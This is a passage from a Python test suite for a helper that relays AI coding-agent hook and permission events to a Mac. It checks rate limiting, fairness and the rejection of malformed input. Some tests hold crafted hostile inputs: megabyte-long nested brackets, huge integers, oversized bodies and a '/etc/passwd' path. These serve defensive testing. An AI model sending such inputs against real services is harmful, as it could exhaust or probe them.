        parse, names = helper.parse_line, helper.names_session

        def slow(real):
            def work(*args):
                with lock:
                    busy[0] += 1
                    most[0] = max(most[0], busy[0])
                time.sleep(0.02)
                with lock:
                    busy[0] -= 1
                return real(*args)
            return work
        self.grok_index(self.a, "{}")
        with mock.patch.object(helper, "parse_line", slow(parse)), \
                mock.patch.object(helper, "names_session", slow(names)):
            clients = [self.ask(self.a) for _ in range(helper.MAX_HOOK_CONNECTIONS)]
            self.assertTrue(wait_until(
                lambda: len(self.from_home(self.a)) == helper.MAX_HOOK_CONNECTIONS))
        self.assertEqual(most[0], 1)
        for client in clients:
            client.close()

    def test_a_followers_lines_are_paid_for_by_its_home(self):
        calls = self.costly(1)
        follower = self.connect(self.a, "broker.sock")
        self.assertTrue(follower.recv(65536))
        follower.sendall(b"{}\n" * 50)
        self.assertTrue(wait_until(lambda: len(calls) == helper.HOME_WORK_BURST + 1))
        self.assertFalse(wait_until(lambda: len(calls) > helper.HOME_WORK_BURST + 1, 0.3))
        self.clock.advance(1 / helper.HOME_WORK_PER_SECOND)
        self.assertTrue(wait_until(lambda: len(calls) == helper.HOME_WORK_BURST + 2))

    def test_a_line_longer_than_a_reply_is_never_parsed(self):
        # Nested lists of a few megabytes, from someone who says they are a
        # follower, held up every home for seconds a line.
        with mock.patch.object(helper, "parse_line") as parse:
            follower = self.connect(self.a, "broker.sock")
            self.assertTrue(follower.recv(65536))
            try:
                follower.sendall(b"[" * (helper.MAX_REPLY_LINE + 1) + b"\n")
            except OSError:
                pass
            self.assertTrue(connection_dropped(follower))
            parse.assert_not_called()
        self.assertTrue(wait_until(lambda: self.relay.hubs[self.a].follower_count() == 0))

    def test_a_request_over_its_homes_rate_is_answered_at_once(self):
        # Dropped with nobody told, so its agent must not wait for an answer
        # that cannot come. Nor is anything looked up for it: that runs ps.
        with mock.patch.object(helper, "HOME_EVENT_BURST", 1), \
                mock.patch.object(helper, "HOME_EVENTS_PER_SECOND", 0):
            read_response(self.ask(self.a, "Stop"))
            with mock.patch.object(helper.HookHome, "decide") as decide, \
                    mock.patch.object(helper, "parse_line") as parse:
                self.assertEqual(read_response(self.ask(self.a))[2], {})
                self.assertEqual(read_response(self.ask(self.a, "OpenCodePermission", {"id": "p"}))[2], {})
                decide.assert_not_called()
                parse.assert_not_called()
            self.assertEqual(self.relay.hubs[self.a].pending, {})
            everything_written(self.relay, self.sink)
            self.assertEqual(len(self.from_home(self.a)), 1)

    def test_a_working_home_never_meets_its_limits(self):
        # Twenty agents in one home, each starting eight tool calls that ask
        # first in the same instant: three events a call. Then an hour of
        # each finishing three calls a second without a pause.
        size = 2048
        event = {"event": "hook", "home": self.a, "body": {"pad": "x" * size}}
        self.sink.gate = threading.Event()
        self.addCleanup(self.sink.gate.set)
        for n in range(480):
            self.assertTrue(self.relay.admit(self.a, size), n)
            # The Mac is reading nothing at all meanwhile, as while a large
            # snapshot is on the wire ahead of it.
            self.assertTrue(self.relay.emit(event), n)
        self.sink.gate.set()
        self.assertTrue(wait_until(lambda: self.relay.waiting == 0))
        for second in range(3600):
            self.clock.advance(1)
            for n in range(60):
                self.assertTrue(self.relay.admit(self.a, size), (second, n))
        self.assertEqual([w for w in self.relay.refresh() if "dropped" in w], [])
        # And the largest body the socket takes, fifteen times over, each
        # passed on before the next.
        largest = {"event": "hook", "home": self.b, "body": {"pad": "x" * (helper.MAX_HOOK_BODY - 11)}}
        for n in range(15):
            self.assertTrue(self.relay.admit(self.b, helper.MAX_HOOK_BODY + 400), n)
            self.assertTrue(self.relay.emit(largest), n)
            self.assertTrue(wait_until(lambda: self.relay.waiting == 0))

    def test_the_end_of_a_hold_is_never_dropped(self):
        # A lost one leaves a row offering Approve for a request that is
        # over. Here the Mac reads nothing, and both homes have filled all
        # that may wait for it.
        self.sink.gate = threading.Event()
        self.addCleanup(self.sink.gate.set)
        with mock.patch.object(helper, "EMIT_HOME_SHARE", 4):
            asked = {"event": "hook", "home": self.b, "rid": "r1", "held": True}
            self.assertTrue(self.relay.emit(asked))
            # In the writer's hands, where it stays until the gate opens.
            self.assertTrue(wait_until(lambda: self.relay.waiting == 0))
            for home in (self.a, self.b):
                for _ in range(10):
                    self.relay.emit({"event": "hook", "home": home})
            self.relay.queue_size = self.relay.waiting
            self.assertFalse(self.relay.emit({"event": "hook", "home": "/home/c"}))
            over = {"event": "hook_resolved", "rid": "r1", "home": self.b}
            self.assertTrue(self.relay.emit(over))
            # Once: a second one has nothing left to end.
            self.assertFalse(self.relay.emit(over))
        self.sink.gate.set()
        self.assertIsNotNone(self.sink.wait_for(is_resolved("r1")))
        self.assertTrue(wait_until(lambda: self.relay.waiting == 0))
        mine = self.sink.matching(lambda e: e.get("rid") == "r1")
        self.assertEqual(mine, [asked, over])

    def test_one_homes_resolutions_never_push_out_anothers(self):
        # Every end of a hold used to count under one share for all homes.
        self.sink.gate = threading.Event()
        self.addCleanup(self.sink.gate.set)
        rid = "victim"
        self.assertTrue(self.relay.emit({"event": "hook", "home": self.b, "rid": rid, "held": True}))
        for n in range(3000):
            self.relay.emit({"event": "hook", "home": self.a, "rid": "a%d" % n, "held": True})
            self.relay.emit({"event": "hook_resolved", "home": self.a, "rid": "a%d" % n})
        self.assertLessEqual(self.relay.shares[self.a].waiting, helper.EMIT_HOME_SHARE + 1)
        self.assertTrue(self.relay.emit({"event": "hook_resolved", "home": self.b, "rid": rid}))
        self.sink.gate.set()
        self.assertIsNotNone(self.sink.wait_for(is_resolved(rid)))

    def test_the_end_of_a_hold_the_mac_never_heard_of_is_not_sent(self):
        self.assertFalse(self.relay.emit({"event": "hook_resolved", "home": self.a, "rid": "x"}))
        # Dropped for want of room, and then over: nothing to say either.
        with mock.patch.object(helper, "EMIT_HOME_SHARE", 0):
            self.assertFalse(self.relay.emit(
                {"event": "hook", "home": self.a, "rid": "y", "held": True}))
        self.assertFalse(self.relay.emit({"event": "hook_resolved", "home": self.a, "rid": "y"}))
        self.assertEqual(everything_written(self.relay, self.sink), [])

    def test_an_event_the_mac_cannot_read_holds_nobody(self):
        # python reads and writes all of these, and the Mac refuses the
        # whole line, so the request was held with nobody told of it. Any
        # user can send them, and a hundred such lines are what the Mac takes
        # a broken helper to send.
        for value in UNREADABLE_ON_MAC:
            raw = b'{"session_id": "s1", "x": %s}' % value
            with mock.patch.object(helper.HookHome, "decide") as decide:
                client = post_hook(self.a, "PermissionRequest", raw=raw)
                self.clients.append(client)
                self.assertEqual(read_response(client)[2], {}, raw[:60])
                decide.assert_not_called()
        self.assertEqual(everything_written(self.relay, self.sink), [])
        for value in READABLE_ON_MAC:
            raw = b'{"session_id": "s1", "x": %s}' % value
            client = post_hook(self.a, "Stop", raw=raw)
            self.clients.append(client)
            read_response(client)
        self.assertEqual(len(everything_written(self.relay, self.sink)), len(READABLE_ON_MAC))

    def test_homes_take_turns_on_a_slow_line(self):
        # On a link slower than what one home may send, its backlog must not
        # stand between another home's held request and the Mac.
        self.sink.gate = threading.Event()
        self.addCleanup(self.sink.gate.set)
        for n in range(200):
            self.assertTrue(self.relay.emit({"event": "hook", "home": self.a, "n": n}))
        self.assertTrue(self.relay.emit({"event": "hook", "home": self.b, "held": True, "rid": "b"}))
        self.sink.gate.set()
        self.assertTrue(wait_until(lambda: len(self.sink.events) == 201))
        order = [e["home"] for e in self.sink.events]
        self.assertLessEqual(order.index(self.b), 3)
        self.assertEqual([e["n"] for e in self.sink.events if e["home"] == self.a], list(range(200)))

    def test_turns_on_the_line_follow_what_each_home_sends(self):
        # One line each in turn would let a home of the longest events hold
        # another to one of its own for each of those, on a slow link.
        self.sink.gate = threading.Event()
        self.addCleanup(self.sink.gate.set)
        self.assertTrue(self.relay.emit({"event": "hook", "home": "/first"}))
        self.assertTrue(wait_until(lambda: self.relay.waiting == 0))
        for n in range(4):
            self.assertTrue(self.relay.emit({"event": "hook", "home": self.a, "pad": "x" * 500000}))
        for n in range(200):
            self.assertTrue(self.relay.emit({"event": "hook", "home": self.b, "n": n}))
        self.sink.gate.set()
        self.assertTrue(wait_until(lambda: len(self.sink.events) == 205))
        order = [e["home"] for e in self.sink.events[1:]]
        last_of_b = len(order) - 1 - order[::-1].index(self.b)
        self.assertLessEqual(order[:last_of_b].count(self.a), 1)

    def test_a_quiet_home_is_owed_no_more_than_its_turn(self):
        long = {"event": "hook", "pad": "x" * 100000}
        for _ in range(30):
            self.assertTrue(self.relay.emit(dict(long, home=self.a)))
        self.assertTrue(wait_until(lambda: len(self.sink.events) == 30))
        self.sink.gate = threading.Event()
        self.addCleanup(self.sink.gate.set)
        self.assertTrue(self.relay.emit({"event": "hook", "home": "/first"}))
        self.assertTrue(wait_until(lambda: self.relay.waiting == 0))
        for home in (self.a, self.b):
            for _ in range(20):
                self.assertTrue(self.relay.emit(dict(long, home=home)))
        self.sink.gate.set()
        self.assertTrue(wait_until(lambda: len(self.sink.events) == 71))
        order = [e["home"] for e in self.sink.events[31:]]
        self.assertIn(order[:20].count(self.a), range(8, 13))

    def test_what_waits_for_the_mac_is_bounded_in_bytes(self):
        self.sink.gate = threading.Event()
        self.addCleanup(self.sink.gate.set)
        event = {"event": "hook", "home": self.a, "pad": "x" * (512 * 1024)}
        taken = sum(self.relay.emit(event) for _ in range(40))
        self.assertLessEqual(taken * 512 * 1024, helper.EMIT_HOME_BYTES + 512 * 1024)
        self.assertGreater(taken, 4)
        self.assertTrue(self.relay.emit({"event": "hook", "home": self.b}))


class FollowerRelayTests(unittest.TestCase):
    """A follower relays what its broker sends. The broker is whoever holds
    the home's lock, possibly the home's own user, so it never decides
    which home or user an event belongs to."""

    def setUp(self):
        self.home = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-follow-"))
        self.addCleanup(shutil.rmtree, self.home, True)
        self.sent = []
        relay = mock.Mock()
        relay.emit = self.sent.append
        self.hub = helper.HookHome(relay, self.home)

    def hook(self, **fields):
        message = {"event": "hook", "rid": "r1", "home": "/root", "user": "root",
                   "path": "/hook/PermissionRequest", "account": None,
                   "peer": ["curl", "claude"], "body": {"session_id": "victim"}, "held": False}
        message.update(fields)
        return message

    def test_event_is_attributed_to_the_followed_home(self):
        self.hub.relay_message(self.hook(extra="x"))
        self.assertEqual(len(self.sent), 1)
        event = self.sent[0]
        self.assertEqual(event["home"], self.home)
        self.assertEqual(event["user"], self.hub.user)
        self.assertNotIn("extra", event)
        self.assertEqual(event["body"], {"session_id": "victim"})
        self.assertIs(event["held"], False)

    def test_held_only_when_announced(self):
        self.hub.relay_message(self.hook(rid="r2", held=True))
        self.assertIs(self.sent[-1]["held"], False)
        self.hub.relay_message({"type": "held", "rid": "r3"})
        self.hub.relay_message(self.hook(rid="r3", held=True))
        self.assertIs(self.sent[-1]["held"], True)

    def test_malformed_events_are_dropped(self):
        for fields in ({"rid": 3}, {"rid": ""}, {"path": "/etc/passwd"}, {"path": None},
                       {"body": "x"}, {"body": None}):
            self.hub.relay_message(self.hook(**fields))
        self.assertEqual(self.sent, [])

    def test_peer_and_account_are_checked_for_shape(self):
        self.hub.relay_message(self.hook(peer=["a", 3, None] + ["b"] * 20, account=7))
        event = self.sent[0]
        self.assertEqual(event["peer"], (["a"] + ["b"] * 20)[:helper.PEER_DEPTH])
        self.assertIsNone(event["account"])

    def test_agent_is_checked_for_shape(self):
        good = {"pid": 4242, "name": "bearcode", "start": "12345"}
        with mock.patch.object(helper, "home_agent",
                               side_effect=lambda agent, uid: helper.valid_agent(agent)) as check:
            self.hub.relay_message(self.hook(agent=good))
        self.assertEqual(self.sent[-1]["agent"], good)
        self.assertEqual(check.call_args[0][1], self.hub.uid)
        for bad in (None, 7, {"pid": True, "name": "kimi", "start": "1"},
                    {"pid": 1, "name": "kimi", "start": "1"},
                    {"pid": 42, "name": "claude", "start": "1"},
                    {"pid": 42, "name": "kimi", "start": ""},
                    {"pid": 42, "name": "kimi", "start": "x" * 200},
                    {"pid": 42, "name": "kimi"}):
            self.hub.relay_message(self.hook(agent=bad))
            self.assertIsNone(self.sent[-1]["agent"], bad)

    def test_oversized_events_are_dropped_and_the_rest_still_flow(self):
        # The Mac drops its whole channel, every home's holds with it, for
        # one event line past 4 MB. A broker may be the home's own user, so
        # nothing it sends may be bigger than its own socket would take.
        big = "x" * (5 * 1024 * 1024)
        for fields in ({"body": {"tool_input": {"command": big}}},
                       {"rid": big},
                       {"rid": "r" * 65},
                       {"account": big}):
            self.hub.relay_message(self.hook(**fields))
            self.assertEqual(self.sent, [], list(fields))
        # A name longer than any process name goes, as a non-string does.
        self.hub.relay_message(self.hook(rid="r8", peer=["curl", big, "claude"]))
        self.hub.relay_message(self.hook(rid="r9"))
        self.assertEqual([event["rid"] for event in self.sent], ["r8", "r9"])
        self.assertEqual(self.sent[0]["peer"], ["curl", "claude"])

    def test_the_largest_body_a_home_socket_takes_still_relays(self):
        # Everything the owner accepts reaches the follower's Mac: a body
        # at MAX_HOOK_BODY, re-escaped by the owner's json.dumps (each
        # character here becomes six bytes), with an account header at
        # http.server's own line limit.
        body = {"tool_input": {"command": "é" * (helper.MAX_HOOK_BODY // 2 - 64)}}
        self.assertLessEqual(len(json.dumps(body, ensure_ascii=False).encode("utf-8")),
                             helper.MAX_HOOK_BODY)
        line = helper.encode_lines([self.hook(body=body, account="é" * 60000)])
        self.hub.relay_message(helper.parse_line(line.rstrip(b"\n")))
        self.assertEqual(len(self.sent), 1)
        self.assertEqual(self.sent[0]["body"], body)
        self.assertLess(len(helper.json_line(self.sent[0])), 4 * 1024 * 1024)

    def test_announced_holds_are_bounded(self):
        for index in range(helper.MAX_HOLDS + 50):
            self.hub.relay_message({"type": "held", "rid": "h%d" % index})
        self.hub.relay_message({"type": "held", "rid": "y" * (1024 * 1024)})
        self.assertEqual(len(self.hub.relayed), helper.MAX_HOLDS)
        self.assertNotIn("y" * (1024 * 1024), self.hub.relayed)
        # Announced again, a hold already known is a replay as before.
        self.hub.relay_message({"type": "held", "rid": "h0"})
        self.assertIn("h0", self.hub.replayed)

    def test_lines_with_overlong_integers_are_refused_before_conversion(self):
        self.assertEqual(helper.parse_line(b'{"pid": 4242, "n": -3, "f": 1.5e3}'),
                         {"pid": 4242, "n": -3, "f": 1500.0})
        edge = "9" * helper.INT_DIGITS_MAX
        self.assertEqual(helper.parse_line(('{"n": -%s}' % edge).encode()), {"n": -int(edge)})
        began = time.monotonic()
        self.assertIsNone(helper.parse_line(b'{"n": ' + b"7" * 4000000 + b"}"))
        self.assertFalse(helper.has_timestamp(b'{"timestamp": "t", "n": ' + b"7" * 1000000 + b"}"))
        # Converted, they would take the stock macOS python minutes.
        self.assertLess(time.monotonic() - began, AT_ONCE)

    def test_agent_of_another_user_is_dropped(self):
        # find_016mzuMYya7ZeBd9XHGFMMit: the broker may be the home's own
        # user, naming another account's Kimi process. Relayed without the
        # agent, the Mac's row stays terminal-only.
        theirs = {"pid": 4242, "name": "kimi-code", "start": "12345"}
        table = "4242 1 %d victim pts/2 kimi-code kimi-code\n" % (self.hub.uid + 1)
        with mock.patch.object(helper, "run_command", side_effect=FakeRunner(ps=table)), \
                mock.patch.object(helper, "process_start", return_value="12345"):
            self.hub.relay_message(self.hook(agent=theirs))
        self.assertIsNone(self.sent[-1]["agent"])
        self.assertEqual(self.sent[-1]["body"], {"session_id": "victim"})

    def test_only_announced_holds_can_be_resolved(self):
        self.hub.relay_message({"event": "hook_resolved", "rid": "someone-elses"})
        self.assertEqual(self.sent, [])
        self.hub.relay_message({"type": "held", "rid": "r4"})
        self.hub.relay_message({"event": "hook_resolved", "rid": "r4", "home": "/root"})
        self.assertEqual(self.sent, [{"event": "hook_resolved", "rid": "r4", "home": self.home}])

    def followed(self, **limits):
        """This hub under a real relay, and the socket its broker holds. What
        its home is made to wait for passes at once, on the relay's clock."""
        self.clock = FakeClock()
        sink = EventSink()
        relay = helper.HookRelay(emit=sink, clock=self.clock)
        self.addCleanup(relay.close)
        self.hub = helper.HookHome(relay, self.home)
        self.hub.stopped = Rests(self.clock)
        ours, theirs = socket.socketpair()
        self.addCleanup(theirs.close)
        self.addCleanup(ours.close)
        theirs.settimeout(2)
        self.hub.broker = ours
        # Threads take no processor time but what a test gives them.
        for name, value in dict({"thread_seconds": ThreadClock()}, **limits).items():
            patch = mock.patch.object(helper, name, value)
            patch.start()
            self.addCleanup(patch.stop)
        return relay, sink, theirs

    def read_from_broker(self, data):
        """Has the hub read `data` and then EOF, as from a broker that sends
        as fast as it is read. Returns when each line was parsed, in seconds
        on the relay's clock."""
        began, parsed, parse = self.clock(), [], helper.parse_line

        def note(line):
            parsed.append(self.clock() - began)
            return parse(line)
        reads = [data[i:i + 65536] for i in range(0, len(data), 65536)] + [b""]
        conn = mock.Mock()
        conn.recv.side_effect = lambda size: reads.pop(0)
        with mock.patch.object(helper, "parse_line", side_effect=note):
            self.hub.read_broker(conn)
        return parsed

    def test_a_brokers_events_are_read_at_its_homes_rate_and_none_is_lost(self):
        relay, sink, _ = self.followed(HOME_EVENT_BURST=20, HOME_EVENTS_PER_SECOND=5)
        lines = helper.encode_lines([self.hook(rid="r%d" % n) for n in range(100)])
        parsed = self.read_from_broker(lines)
        self.assertEqual(len(parsed), 100)
        for n, at in enumerate(parsed):
            self.assertLessEqual(n + 1, 20 + 5 * at + 2, "%d lines in %.1f s" % (n + 1, at))
        self.assertLess(parsed[-1], 20)
        self.assertEqual([e["rid"] for e in everything_written(relay, sink)],
                         ["r%d" % n for n in range(100)])
        self.assertEqual([w.split(" from ")[0] for w in relay.dropped_warnings()], ["slowed hook events"])

    def test_a_brokers_lines_are_paid_for_by_their_length(self):
        # Whatever they turn out to mean: nothing is known of that before
        # they are parsed, and parsing is what costs.
        relay, sink, _ = self.followed(HOME_BYTE_BURST=100000, HOME_BYTES_PER_SECOND=10000)
        parsed = self.read_from_broker((b'{"type": "none", "x": "' + b"x" * 9977 + b'"}\n') * 30)
        self.assertEqual(len(parsed), 30)
        for n, at in enumerate(parsed):
            self.assertLessEqual(10000 * n, 100000 + 10000 * at + 1000, "%d lines in %.1f s" % (n, at))
        self.assertLess(parsed[-1], 21)
        self.assertEqual(everything_written(relay, sink), [])

    def test_a_brokers_lines_are_paid_for_by_the_time_they_take(self):
        # Blank ones and words about holds cost it nothing to send, by the
        # million, and each is a little python here.
        spending = ThreadClock()
        relay, _, _ = self.followed(thread_seconds=spending)
        parse = helper.parse_line

        def costly(line):
            spending.spend(0.5)
            return parse(line)
        for line in (b"\n", b'{"type": "held", "rid": "x"}\n', b'{"type": "pending", "rids": []}\n'):
            relay.shares.clear()
            with mock.patch.object(helper, "parse_line", costly):
                parsed = self.read_from_broker(line * 20)
            for n, at in enumerate(parsed):
                self.assertLessEqual(0.5 * n, helper.HOME_WORK_BURST + helper.HOME_WORK_PER_SECOND * at + 0.6)
            self.assertGreater(
                parsed[-1], (0.5 * 18 - helper.HOME_WORK_BURST) / helper.HOME_WORK_PER_SECOND)

    def test_a_line_longer_than_an_event_ends_the_brokers_connection_unparsed(self):
        # Parsing one of 8 MB held every thread of this process up for
        # seconds, whoever they were working for.
        relay, sink, _ = self.followed()
        whole = helper.encode_lines([self.hook(rid="r1")])
        long = self.hook(rid="r2", body={"x": "y" * helper.MAX_RELAYED_EVENT})
        self.assertEqual(len(self.read_from_broker(
            whole + helper.encode_lines([long, self.hook(rid="r3")]))), 1)
        self.assertEqual([e["rid"] for e in everything_written(relay, sink)], ["r1"])
        # One that does not end is no better.
        self.assertEqual(len(self.read_from_broker(whole + b"[" * (helper.MAX_RELAYED_EVENT + 65536))), 1)

    def test_a_brokers_event_the_mac_cannot_read_is_let_go(self):
        relay, sink, broker = self.followed()
        for n, value in enumerate(UNREADABLE_ON_MAC):
            rid = "r%d" % n
            self.hub.relay_message({"type": "held", "rid": rid})
            message = helper.parse_line(b'{"event": "hook", "rid": "%s", "path": "/hook/PermissionRequest", '
                                        b'"held": true, "body": {"x": %s}}' % (rid.encode(), value))
            self.assertIsNotNone(message, value[:40])
            self.hub.relay_message(message)
            self.assertEqual(json.loads(broker.recv(65536)), {"type": "reply", "rid": rid, "body": {}})
        self.assertEqual(everything_written(relay, sink), [])

    def test_a_broker_resolving_holds_it_never_relayed_sends_nothing(self):
        # Announcing and ending holds costs a broker nothing, so on its own
        # it must reach no Mac.
        relay, sink, _ = self.followed()
        for n in range(500):
            self.hub.relay_message({"type": "held", "rid": "h%d" % n})
            self.hub.relay_message({"event": "hook_resolved", "rid": "h%d" % n})
        self.hub.relay_message({"type": "held", "rid": "real"})
        self.hub.relay_message(self.hook(rid="real", held=True))
        self.hub.relay_message({"event": "hook_resolved", "rid": "real"})
        self.assertEqual([(e["event"], e["rid"]) for e in everything_written(relay, sink)],
                         [("hook", "real"), ("hook_resolved", "real")])

    def test_a_request_its_mac_has_no_room_for_has_a_follower_leave(self):
        # It could not be shown here, and the owner took this helper for a
        # Mac that could answer it, so the agent waited out the hold for
        # nobody.
        relay, sink, broker = self.followed(EMIT_HOME_SHARE=3)
        sink.gate = threading.Event()
        self.addCleanup(sink.gate.set)
        self.hub.relay_message(self.hook(rid="s0"))
        self.assertTrue(wait_until(lambda: relay.waiting == 0))
        self.assertTrue(relay.has_room(self.home))
        for n in range(1, 5):
            # What is only news is dropped, and nobody waits for it.
            self.hub.relay_message(self.hook(rid="s%d" % n))
        self.assertFalse(relay.has_room(self.home))
        self.assertFalse(answered_within(broker, 0.05))
        self.hub.relay_message({"type": "held", "rid": "h1"})
        self.hub.relay_message(self.hook(rid="h1", held=True))
        # EOF, and no reply: another Mac may have it on screen.
        self.assertEqual(broker.recv(65536), b"")
        # The Mac reads again, and the owner says what is still open. It is
        # news here, not a replay of something shown.
        sink.gate.set()
        self.assertTrue(wait_until(lambda: relay.has_room(self.home)))
        for message in ({"type": "pending", "rids": ["h1"]}, {"type": "held", "rid": "h1"},
                        self.hook(rid="h1", held=True), {"event": "hook_resolved", "rid": "h1"}):
            self.hub.relay_message(message)
        self.assertEqual([(e["event"], e["rid"]) for e in everything_written(relay, sink)][-2:],
                         [("hook", "h1"), ("hook_resolved", "h1")])

    def test_a_reply_never_waits_for_a_broker_that_does_not_read(self):
        # The thread that passes it on is the one that answers the Mac for
        # every home.
        relay, _, broker = self.followed()
        relay.hubs[self.home] = self.hub
        self.hub.relayed.add("h1")
        ours = self.hub.broker
        ours.setblocking(False)
        try:
            while True:
                ours.send(b"x" * 1024)
        except BlockingIOError:
            pass
        ours.settimeout(helper.BROKER_SEND_TIMEOUT)
        with mock.patch.object(helper, "drop_connection") as drop:
            began = time.monotonic()
            self.assertEqual(relay.handle_reply({"rid": "h1", "body": {}}), HookRelayTests.NOBODY)
            self.assertLess(time.monotonic() - began, helper.BROKER_SEND_TIMEOUT / 2)
            drop.assert_not_called()
        # Nothing went half way, so once there is room again it goes.
        while broker.recv(65536)[-1:] == b"x" and answered_within(broker, 0.05):
            pass
        self.assertEqual(relay.handle_reply({"rid": "h1", "body": {}}), {"ok": True})
        self.assertEqual(json.loads(broker.recv(65536)), {"type": "reply", "rid": "h1", "body": {}})

    def lines_from(self, chunks, limit=helper.MAX_RELAYED_EVENT):
        """What read_lines makes of these reads, then EOF."""
        reads = list(chunks) + [b""]
        sock = mock.Mock()
        sock.recv.side_effect = lambda size: reads.pop(0)
        return list(helper.read_lines(sock, lambda: False, limit))

    def test_lines_are_split_wherever_the_reads_fall(self):
        whole = b'{"a": 1}\n\n{"b": 2}\n{"c"'
        expected = [b'{"a": 1}', b"", b'{"b": 2}']
        self.assertEqual(self.lines_from([whole]), expected)
        self.assertEqual(self.lines_from(whole[i:i + 1] for i in range(len(whole))), expected)
        self.assertEqual(self.lines_from([whole[:9], whole[9:]]), expected)

    def test_short_lines_cost_a_broker_no_more_than_long_ones(self):
        # Whoever holds a home's lock is its broker, and copying the rest of
        # a read for every line in it let blank ones keep a thread of the
        # helper every home shares busy for as long as they came. This much
        # at once cost over ten seconds that way, and costs a fraction of one.
        blank = b"\n" * (1024 * 1024)
        began = time.monotonic()
        self.assertEqual(len(self.lines_from([blank])), len(blank))
        self.assertLess(time.monotonic() - began, 4)

    def test_a_line_past_the_limit_stops_the_reading(self):
        # Whether or not it ends, and whether or not it does so in the read
        # it began in.
        for chunks in ([b"a\n" + b"x" * 60, b"x" * 60, b"\nlate\n"],
                       [b"a\n" + b"x" * 60, b"x" * 60 + b"\nlate\n"],
                       [b"a\n" + b"x" * 120 + b"\nlate\n"]):
            self.assertEqual(self.lines_from(chunks, 100), [b"a"])
        self.assertEqual(self.lines_from([b"a\n" + b"x" * 60, b"x" * 40 + b"\nlate\n"], 100),
                         [b"a", b"x" * 100, b"late"])
        # And no more is read of one that goes on and on.
        endless = mock.Mock()
        endless.recv.side_effect = [b"x" * 60] * 20 + [b""]
        self.assertEqual(list(helper.read_lines(endless, lambda: False, 100)), [])
        self.assertEqual(endless.recv.call_count, 2)

    def test_a_request_id_that_is_no_string_ends_nothing(self):
        for rid in ([], {}, None, 7):
            self.hub.relay_message(self.hook(rid=rid))
            self.hub.relay_message({"type": "held", "rid": rid})
            self.hub.relay_message({"event": "hook_resolved", "rid": rid})
        self.assertEqual(self.sent, [])


class LockWatch(object):
    """Stands in for `threading` in the helper. Its locks go by the name of
    what holds them, and it knows which ones each thread has. Two threads
    that could each keep the other waiting need not meet for that to show: it
    is enough that one took a lock with another held, or waited for something
    with one held, at any time and however it ended."""

    # The order they may be taken in, and what may be waited for with which.
    ORDER = ("HookHome.transition", "HookHome.turn", "HookHome.lock", "send_lock",
             "HookHome.broker_send", "HookRelay.lock")
    MAY_WAIT = {("HookHome.transition", "a child"), ("HookHome.transition", "a socket"),
                ("send_lock", "a socket"), ("HookHome.broker_send", "a socket")}

    def __init__(self, test):
        self.mine = threading.local()
        self.orders, self.waits, self.endless = set(), set(), set()
        for name in ("_UMASK_LOCK", "_UNREAPED_LOCK", "_LATE_LOCK"):
            self.patch(test, helper, name, self.Lock(name))
        for call in ("accept", "connect", "recv", "recvmsg", "sendall"):
            self.patch(test, socket.socket, call, self.waiting(getattr(socket.socket, call), "a socket"))
        self.patch(test, subprocess.Popen, "wait", self.waiting(subprocess.Popen.wait, "a child"))
        self.patch(test, helper, "threading", self)

    def patch(self, test, *args):
        patch = mock.patch.object(*args)
        patch.start()
        test.addCleanup(patch.stop)

    def __getattr__(self, name):
        return getattr(threading, name)

    def held(self):
        if not hasattr(self.mine, "held"):
            self.mine.held = []
        return self.mine.held

    def wait(self, what, but=None):
        """Something is waited for, with every lock this thread has still
        held but the one that the wait itself lets go of."""
        for lock in self.held():
            if lock is not but:
                self.waits.add((lock.name, what))

    def waiting(self, real, what):
        def call(*args, **kwargs):
            self.wait(what)
            return real(*args, **kwargs)
        return call

    def Lock(self, name=None):
        return WatchedLock(self, name or self.name_of_new())

    def name_of_new(self):
        """What the lock being made is for, from the line that makes it."""
        frame = sys._getframe(1)
        while frame.f_globals is not vars(helper):
            frame = frame.f_back
        kept_by, name = re.match(r" *(self\.)?(\w+) = ", linecache.getline(
            helper.__file__, frame.f_lineno)).groups()
        return "%s.%s" % (type(frame.f_locals["self"]).__name__, name) if kept_by else name

    def Condition(self, lock=None):
        condition = threading.Condition(lock or self.Lock())
        wait = condition.wait
        condition.wait = lambda timeout=None: (self.wait("an event", lock), wait(timeout))[1]
        return condition

    def Event(self):
        event = threading.Event()
        event.wait = self.waiting(event.wait, "an event")
        return event

    def Thread(self, *args, **kwargs):
        thread = threading.Thread(*args, **kwargs)
        join = thread.join

        def joining(timeout=None):
            self.wait("a thread")
            if timeout is None:
                self.endless.add(thread.name)
            join(timeout)
        thread.join = joining
        return thread


class WatchedLock(object):
    def __init__(self, watch, name):
        self.watch, self.name, self.lock = watch, name, threading.Lock()

    def acquire(self, blocking=True, timeout=-1):
        if blocking:
            self.watch.orders.update((held.name, self.name) for held in self.watch.held())
        got = self.lock.acquire(blocking, timeout)
        if got:
            self.watch.held().append(self)
        return got

    def release(self):
        self.watch.held().remove(self)
        self.lock.release()

    def locked(self):
        return self.lock.locked()

    __enter__ = acquire

    def __exit__(self, *error):
        self.release()


class HomeOverTimeTests(unittest.TestCase):
    """What a home owes for the time its threads take must come of what is
    sent there, never of how long the helper has been up. Its loops wake a
    few times every few seconds whether or not anything comes, and what that
    takes adds up to seconds a day. Here days pass by the relay's own clock,
    and each thread is said to have had the part of them that waking takes."""

    # Twenty microseconds, twice a second, as measured.
    WAKING = 40e-6

    def setUp(self):
        self.home = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbt-"))
        self.addCleanup(shutil.rmtree, self.home, True)
        os.makedirs(os.path.join(self.home, ".swarmbar"))
        open(os.path.join(self.home, ".swarmbar", "swarmbar-remote-hook.sh"), "w").close()
        self.clock, self.waking, self.paid = FakeClock(), self.WAKING, {}
        begin, count = threading.Thread.start, helper.HookHome.count

        def beginning(thread):
            thread.began = self.clock()
            begin(thread)

        def seconds():
            now = self.clock()
            return (now - getattr(threading.current_thread(), "began", now)) * self.waking

        def paying(hub):
            now = self.clock()
            count(hub)
            self.paid[threading.current_thread()] = now
        for patch in (
                mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home}),
                mock.patch.object(helper, "LOCK_RETRY_SECONDS", 0.05),
                mock.patch.object(helper, "SERVE_POLL_SECONDS", 0.05),
                mock.patch.object(helper, "HOLD_POLL_SECONDS", 0.05),
                mock.patch.object(helper, "BROKER_SEND_TIMEOUT", 0.2),
                mock.patch.object(helper, "agent_processes", return_value=[]),
                mock.patch.object(threading.Thread, "start", beginning),
                mock.patch.object(helper, "thread_seconds", seconds),
                mock.patch.object(helper.HookHome, "count", paying)):
            patch.start()
            self.addCleanup(patch.stop)
        self.relays = []

    def relay(self):
        """One more Mac's relay, once it serves the home or follows there."""
        sink = EventSink()
